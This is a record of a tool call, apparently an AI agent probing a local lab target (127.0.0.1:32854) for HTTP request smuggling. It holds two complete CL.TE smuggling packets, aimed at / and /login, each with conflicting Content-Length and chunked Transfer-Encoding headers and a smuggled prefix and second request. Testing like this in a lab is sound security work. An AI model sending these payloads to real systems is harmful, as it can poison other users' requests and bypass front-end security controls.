# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"cl_te_smuggling_test","next_movements":[],"server_name":"","tool_compose_payload":"[{\"call_id\":\"cl_te_root\",\"tool_name\":\"send_http_request_packet\",\"call_intent\":\"对/端点发送CL.TE走私包(Content-Length:13 + Transfer-Encoding:chunked，前缀SMUGGLED污染后续请求)观察前后端解析错位\",\"depends_on\":[],\"params\":{\"packet\":\"POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32854\\r\\nContent-Length: 13\\r\\nTransfer-Encoding: chunked\\r\\nConnection: keep-alive\\r\\n\\r\\n0\\r\\n\\r\\nSMUGGLED\\r\\nGET / HTTP/1.1\\r\\nHost: 127.0.0.1:32854\\r\\n\\r\\n\",\"https\":\"no\",\"redirect-times\":0,\"timeout-seconds\":10,\"regexp-match\":\"^(HTTP/|Server|Date|Content-|Location|Connection|Transfer)\",\"context-line\":20}},{\"call_id\":\"cl_te_login\",\"tool_name\":\"send_http_request_packet\",\"call_intent\":\"对/login端点发送CL.TE走私包观察错位\",\"depends_on\":[],\"params\":{\"packet\":\"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32854\\r\\nContent-Length: 13\\r\\nTransfer-Encoding: chunked\\r\\nConnection: keep-alive\\r\\n\\r\\n0\\r\\n\\r\\nSMUGGLED\\r\\nGET /login HTTP/1.1\\r\\nHost: 127.0.0.1:32854\\r\\n\\r\\n\",\"https\":\"no\",\"redirect-times\":0,\"timeout-seconds\":10,\"regexp-match\":\"^(HTTP/|Server|Date|Content-|Location|Connection|Transfer)\",\"context-line\":20}}]"}
```

